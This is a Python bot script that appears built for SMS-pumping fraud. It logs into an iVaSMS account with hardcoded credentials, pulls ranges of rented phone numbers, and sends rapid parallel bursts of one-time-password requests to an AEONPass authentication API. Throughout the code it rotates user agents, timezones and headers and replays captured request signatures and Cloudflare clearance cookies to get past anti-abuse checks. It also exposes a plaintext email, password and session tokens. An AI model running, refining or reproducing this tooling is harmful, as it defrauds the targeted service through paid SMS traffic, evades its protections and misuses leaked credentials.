# -*- coding: utf-8 -*-
# =================================================================================
# --- Israel's Ultra-Fast OTP Request Bot v3.0 ---
# =================================================================================
# Description: Monitors live SMS feed, adds latest range, blasts 100 OTPs in 5 seconds
# =================================================================================

import requests
from bs4 import BeautifulSoup
import time
import re
import random
import pytz
from datetime import datetime
import concurrent.futures
from threading import Lock

try:
    from fake_useragent import UserAgent
    ua = UserAgent()
    USE_FAKE_UA = True
except:
    USE_FAKE_UA = False
    print("[!] fake-useragent not available. Install: pip install fake-useragent")

# --- Configuration ---
BOT_NAME = "Israel Ultra-Fast OTP Bot"
EMAIL = "tommyofwallstreet@gmail.com"
PASSWORD = "Ayomide0123"

# Search configuration
SMS_APP_FILTER = "AUTHMSG"  # The app to monitor (can be changed to WhatsApp, etc.)
WAIT_AFTER_REQUESTS = 50  # Seconds to wait before flushing
MAX_WORKERS = 20  # Number of parallel threads for OTP requests (increase for more speed)

# Cloudflare cookies - UPDATE THESE!
CF_COOKIES = {
    "cf_clearance": "eiUhMiklSKm6Nql8_dD08YGTIOx8omXhIHAoKU4OYlU-1761978107-1.2.1.1-2Ki4HpWVQb89CswIeyg68c2FTJWe.6ls1AqQJWVyQ6QGx7kzm5WQw6dJ2GYkmdlx5b2nEm4A0TSLq6VC7tzK2htXo3YBZ0BJRGsKqoQ7EjW3J.3qcTSUBNd5boPkUUU.c0wZ2I6_xfhdKNdwvTKBBYxGbtdy6kVaWETPOWkl1Ip80pCD5GmhoOTIoWZJAVTk5Hv0uCkYaRuvjQ7vLwcfuYs7iMFDjd.cfCWBR9GwfzU",
    "_fbp": "fb.1.1757556991086.327851823347655865"
}

# AEONPass API Configuration
AEONPASS_API_URL = "https://apv2-gatewayapp-prod-westus3.azurewebsites.net/api/auth/send-otp"
API_SIGNATURES = [
    "1761917788:Zu8mnHMWcYLfXvKlT5bQlsN/0Yjgjzk29lksuAFBD5s=",
]

# --- API Endpoints ---
BASE_URL = "https://www.ivasms.com"
LOGIN_URL = f"{BASE_URL}/login"
SMS_HISTORY_PAGE_URL = f"{BASE_URL}/portal/sms/test/sms?app={SMS_APP_FILTER}"
SMS_HISTORY_API_URL = f"{BASE_URL}/portal/sms/test/sms"
TEST_NUMBERS_PAGE_URL = f"{BASE_URL}/portal/numbers/test"
TEST_NUMBERS_API_URL = f"{BASE_URL}/portal/numbers/test"
ADD_NUMBER_API_URL = f"{BASE_URL}/portal/numbers/termination/number/add"
MY_NUMBERS_URL = f"{BASE_URL}/portal/live/my_sms"
REMOVE_ALL_NUMBERS_API_URL = f"{BASE_URL}/portal/numbers/return/allnumber/bluck"
GET_NUMBER_LIST_API_URL = f"{BASE_URL}/portal/live/getNumbers"

# --- User Agent Rotation ---
MOBILE_USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 13; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/111.0.0.0 Mobile Safari/537.36",
]

ACCEPT_LANGUAGES = ["en-US,en;q=0.9", "en-GB,en;q=0.9", "en-CA,en;q=0.9"]
TIMEZONES = ["America/New_York", "America/Los_Angeles", "America/Chicago", "Europe/London"]

# Thread-safe counter
success_lock = Lock()
success_count = 0

# --- Fingerprint Rotation Functions ---
def get_random_otp_headers():
    """Generate randomized headers for OTP requests."""
    if USE_FAKE_UA:
        user_agent = ua.random
    else:
        user_agent = random.choice(MOBILE_USER_AGENTS)
    
    is_mobile = "Mobile" in user_agent or "iPhone" in user_agent
    timezone = random.choice(TIMEZONES)
    target_tz = pytz.timezone(timezone)
    now_tz = datetime.now(target_tz)
    
    x_timestamp = now_tz.strftime("%a, %d %b %Y %H:%M:%S ") + now_tz.strftime("%z")
    signature = random.choice(API_SIGNATURES)
    
    return {
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": random.choice(ACCEPT_LANGUAGES),
        "Connection": "keep-alive",
        "Content-Type": "application/json",
        "Origin": "https://portal.aeonpass.com",
        "Referer": "https://portal.aeonpass.com/",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "cross-site",
        "User-Agent": user_agent,
        "sec-ch-ua-mobile": "?1" if is_mobile else "?0",
        "sec-ch-ua-platform": "\"Android\"" if "Android" in user_agent else "\"iOS\"",
        "x-signature": signature,
        "x-timestamp": x_timestamp,
        "x-timezone": timezone,
    }

def request_otp_for_number(phone_number):
    """Request OTP for a single phone number - optimized for speed."""
    global success_count
    
    payload = {"identifier": phone_number}
    headers = get_random_otp_headers()
    
    try:
        response = requests.post(AEONPASS_API_URL, headers=headers, json=payload, timeout=10)
        if response.status_code == 200:
            with success_lock:
                success_count += 1
            return True
        return False
    except:
        return False

def blast_otp_requests(phone_numbers):
    """Send OTP requests in parallel - ULTRA FAST."""
    global success_count
    success_count = 0
    
    print(f"[*] Blasting {len(phone_numbers)} OTP requests with {MAX_WORKERS} threads...")
    start_time = time.time()
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
        futures = [executor.submit(request_otp_for_number, num) for num in phone_numbers]
        concurrent.futures.wait(futures)
    
    elapsed = time.time() - start_time
    print(f"[+] Completed {success_count}/{len(phone_numbers)} OTP requests in {elapsed:.2f} seconds!")
    print(f"[+] Speed: {len(phone_numbers)/elapsed:.1f} requests/second")

# --- iVaSMS Functions ---
def get_latest_sms_number(session):
    """Monitor live SMS feed and get the latest phone number."""
    print(f"\n[*] Checking live SMS feed (app={SMS_APP_FILTER})...")
    
    try:
        # Get the page first for CSRF token
        page_response = session.get(SMS_HISTORY_PAGE_URL, timeout=20)
        soup = BeautifulSoup(page_response.text, 'html.parser')
        
        # Extract server time from button
        server_time_button = soup.find('button', class_='btn-sidebar')
        if not server_time_button:
            print("[!] Could not find server time")
            return None, None
        
        server_time_match = re.search(r'(\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2})', server_time_button.text)
        if not server_time_match:
            print("[!] Could not parse server time")
            return None, None
        
        server_time = datetime.strptime(server_time_match.group(0), '%Y-%m-%d %H:%M:%S')
        
        # Query the API for latest SMS
        params = {
            'app': SMS_APP_FILTER,
            'draw': '1',
            'start': '0',
            'length': '25',
            'search[value]': '',
            'order[0][column]': '4',
            'order[0][dir]': 'desc',
            '_': int(time.time() * 1000),
        }
        
        # Add column definitions
        for i, col in enumerate(['range', 'termination.test_number', 'originator', 'messagedata', 'senttime']):
            params[f'columns[{i}][data]'] = col
        
        headers = {
            'Accept': 'application/json, text/javascript, */*; q=0.01',
            'Referer': SMS_HISTORY_PAGE_URL,
            'X-Requested-With': 'XMLHttpRequest'
        }
        
        api_response = session.get(SMS_HISTORY_API_URL, params=params, headers=headers, timeout=20)
        data = api_response.json()
        
        # Find the most recent SMS (within last 60 seconds)
        for message in data.get('data', []):
            message_time = datetime.strptime(message.get('senttime'), '%Y-%m-%d %H:%M:%S')
            time_diff = abs((server_time - message_time).total_seconds())
            
            if time_diff <= 60:
                phone_number = BeautifulSoup(message.get('termination', {}).get('test_number', ''), 'html.parser').get_text(strip=True)
                range_name = message.get('range', 'Unknown')
                
                if phone_number:
                    print(f"[+] Found latest SMS: {phone_number} from range '{range_name}'")
                    return phone_number, range_name
        
        print("[!] No recent SMS found (within 60 seconds)")
        return None, None
        
    except Exception as e:
        print(f"[!!!] Error getting latest SMS: {e}")
        return None, None

def search_number_for_termination_id(session, phone_number):
    """Search for a specific phone number to get its termination_id."""
    print(f"[*] Searching for termination_id of: {phone_number}")
    
    try:
        page_response = session.get(TEST_NUMBERS_PAGE_URL, timeout=20)
        soup = BeautifulSoup(page_response.text, 'html.parser')
        csrf_token = soup.find('meta', {'name': 'csrf-token'})['content']
        
        params = {
            'draw': '1',
            'start': '0',
            'length': '50',
            'search[value]': phone_number,  # Search for the specific number
            'order[0][column]': '1',
            'order[0][dir]': 'asc',
            '_': int(time.time() * 1000),
        }
        
        # Add column definitions
        for i, col in enumerate(['range', 'test_number', 'term', 'P2P', 'A2P', 
                                  'Limit_Range', 'limit_cli_a2p', 'limit_did_a2p',
                                  'limit_cli_did_a2p', 'limit_cli_p2p', 'limit_did_p2p',
                                  'limit_cli_did_p2p', 'updated_at', 'action']):
            params[f'columns[{i}][data]'] = col
        
        headers = {
            'Accept': 'application/json, text/javascript, */*; q=0.01',
            'Referer': TEST_NUMBERS_PAGE_URL,
            'X-CSRF-TOKEN': csrf_token,
            'X-Requested-With': 'XMLHttpRequest',
        }
        
        search_response = session.get(TEST_NUMBERS_API_URL, params=params, headers=headers, timeout=20)
        search_data = search_response.json()
        
        if not search_data.get('data'):
            print("[!] Number not found in test pool")
            return None, None, None
        
        # Get the first result (should be exact match)
        result = search_data['data'][0]
        termination_id = result.get('id')
        range_name = result.get('range', 'Unknown')
        
        print(f"[+] Found termination_id: {termination_id} for range '{range_name}'")
        return termination_id, range_name, csrf_token
        
    except Exception as e:
        print(f"[!!!] Search error: {e}")
        return None, None, None

def add_range_to_account(session, csrf_token, termination_id, range_name):
    """Add the entire range to account."""
    try:
        print(f"[*] Adding range '{range_name}' to account...")
        
        add_payload = {'_token': csrf_token, 'id': termination_id}
        headers = {
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'Referer': TEST_NUMBERS_PAGE_URL,
            'X-CSRF-TOKEN': csrf_token,
            'X-Requested-With': 'XMLHttpRequest',
        }
        
        add_response = session.post(ADD_NUMBER_API_URL, data=add_payload, headers=headers, timeout=20)
        add_data = add_response.json()
        
        if "done" in add_data.get("message", "").lower():
            print(f"[+] Range '{range_name}' added successfully!")
            return True
        else:
            print(f"[!] Failed to add range: {add_data.get('message', 'Unknown error')}")
            return False
            
    except Exception as e:
        print(f"[!] Error adding range: {e}")
        return False

def get_all_numbers_from_range(session, termination_id, range_name):
    """Get all ~100 numbers from the added range."""
    print(f"[*] Fetching all numbers from range '{range_name}'...")
    
    try:
        # Get fresh CSRF token
        page_response = session.get(MY_NUMBERS_URL, timeout=20)
        soup = BeautifulSoup(page_response.text, 'html.parser')
        csrf_token = soup.find('meta', {'name': 'csrf-token'})['content']
        
        payload = {'termination_id': termination_id, '_token': csrf_token}
        headers = {
            'Accept': '*/*',
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'Referer': MY_NUMBERS_URL,
            'X-CSRF-TOKEN': csrf_token,
            'X-Requested-With': 'XMLHttpRequest',
        }
        
        response = session.post(GET_NUMBER_LIST_API_URL, data=payload, headers=headers, timeout=20)
        numbers_data = response.json()
        
        if numbers_data and isinstance(numbers_data, list):
            numbers = [item.get('Number') for item in numbers_data if item.get('Number')]
            print(f"[+] Retrieved {len(numbers)} numbers from range '{range_name}'")
            return numbers
        else:
            print(f"[!] No numbers found in range '{range_name}'")
            return []
            
    except Exception as e:
        print(f"[!] Error fetching numbers: {e}")
        return []

def flush_all_numbers(session):
    """Remove all numbers from the account."""
    print("\n[*] Flushing all numbers...")
    try:
        page_response = session.get(MY_NUMBERS_URL, timeout=20)
        soup = BeautifulSoup(page_response.text, 'html.parser')
        csrf_token = soup.find('meta', {'name': 'csrf-token'})['content']
        
        headers = {
            'Accept': '*/*',
            'X-CSRF-TOKEN': csrf_token,
            'X-Requested-With': 'XMLHttpRequest',
            'Referer': MY_NUMBERS_URL
        }
        
        response = session.post(REMOVE_ALL_NUMBERS_API_URL, headers=headers, timeout=20)
        
        if "NumberDone" in response.text or "NumberNot" in response.text:
            print("[+] Flush successful!")
            return True
        else:
            print(f"[!] Unexpected flush response: {response.text[:100]}")
            return False
            
    except Exception as e:
        print(f"[!!!] Flush error: {e}")
        return False

# --- Main Cycle ---
def run_cycle(session):
    """Execute one complete cycle."""
    cycle_start = time.time()
    
    # Step 1: Get latest SMS number from live feed
    phone_number, range_name_from_sms = get_latest_sms_number(session)
    
    if not phone_number:
        print("[!] No recent SMS found. Waiting 10 seconds...")
        time.sleep(10)
        return False
    
    # Step 2: Search that number to get termination_id
    termination_id, range_name, csrf_token = search_number_for_termination_id(session, phone_number)
    
    if not termination_id:
        print("[!] Could not find termination_id. Retrying...")
        time.sleep(5)
        return False
    
    # Step 3: Add the range
    if not add_range_to_account(session, csrf_token, termination_id, range_name):
        print("[!] Failed to add range. Retrying...")
        time.sleep(5)
        return False
    
    # Step 4: Wait for range to activate
    print("[*] Waiting 3 seconds for range to activate...")
    time.sleep(3)
    
    # Step 5: Get all numbers from the range
    phone_numbers = get_all_numbers_from_range(session, termination_id, range_name)
    
    if not phone_numbers:
        print("[!] No numbers retrieved. Flushing and retrying...")
        flush_all_numbers(session)
        return False
    
    # Step 6: BLAST OTP requests (ULTRA FAST)
    blast_otp_requests(phone_numbers)
    
    # Step 7: Wait before flushing
    print(f"\n[*] Waiting {WAIT_AFTER_REQUESTS} seconds before flush...")
    time.sleep(WAIT_AFTER_REQUESTS)
    
    # Step 8: Flush
    flush_all_numbers(session)
    
    cycle_time = time.time() - cycle_start
    print(f"\n[✓] Cycle complete in {cycle_time:.2f} seconds")
    
    return True

def main():
    """Main function."""
    print("="*60)
    print(f"--- {BOT_NAME} ---")
    print("="*60)
    print(f"SMS App Filter: {SMS_APP_FILTER}")
    print(f"Wait After Requests: {WAIT_AFTER_REQUESTS}s")
    print(f"Parallel Threads: {MAX_WORKERS}")
    print("="*60)
    
    if not CF_COOKIES.get("cf_clearance"):
        print("\n[!!!] ERROR: Update CF_COOKIES!")
        return
    
    try:
        with requests.Session() as session:
            # Set headers
            session.headers.update({
                "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
                "accept-language": "en-NG,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
                "referer": "https://www.ivasms.com/",
                "sec-ch-ua": '"Chromium";v="137", "Not/A)Brand";v="24"',
                "sec-ch-ua-mobile": "?1",
                "sec-ch-ua-platform": '"Android"',
                "sec-fetch-dest": "document",
                "sec-fetch-mode": "navigate",
                "sec-fetch-site": "same-origin",
                "upgrade-insecure-requests": "1",
                "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"
            })
            
            session.cookies.update(CF_COOKIES)
            
            # Login
            print("[*] Authenticating...")
            response = session.get(LOGIN_URL, timeout=20)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            csrf_token_tag = soup.find('input', {'name': '_token'})
            if not csrf_token_tag:
                print("[!!!] AUTH FAILED: No CSRF token")
                return
            
            login_payload = {
                '_token': csrf_token_tag['value'],
                'email': EMAIL,
                'password': PASSWORD
            }
            
            login_response = session.post(LOGIN_URL, data=login_payload, headers={'Referer': LOGIN_URL}, timeout=20)
            
            if "login" not in login_response.url and "Logout" in login_response.text:
                print("[SUCCESS] Authenticated!\n")
            else:
                print(f"[!!!] AUTH FAILED. URL: {login_response.url}")
                return
            
            # Run continuous cycles
            print("[*] Starting continuous monitoring...\n")
            cycle_count = 0
            
            while True:
                cycle_count += 1
                print(f"\n{'='*60}")
                print(f"CYCLE #{cycle_count}")
                print(f"{'='*60}")
                
                success = run_cycle(session)
                
                if success:
                    print(f"\n[*] Cycle #{cycle_count} complete. Starting next cycle...")
                else:
                    print(f"\n[!] Cycle #{cycle_count} had issues. Retrying...")
                
                time.sleep(3)
                
    except KeyboardInterrupt:
        print("\n\n[!!!] Shutdown (Ctrl+C)")
    except Exception as e:
        print(f"[!!!] CRITICAL ERROR: {e}")

if __name__ == "__main__":
    main()
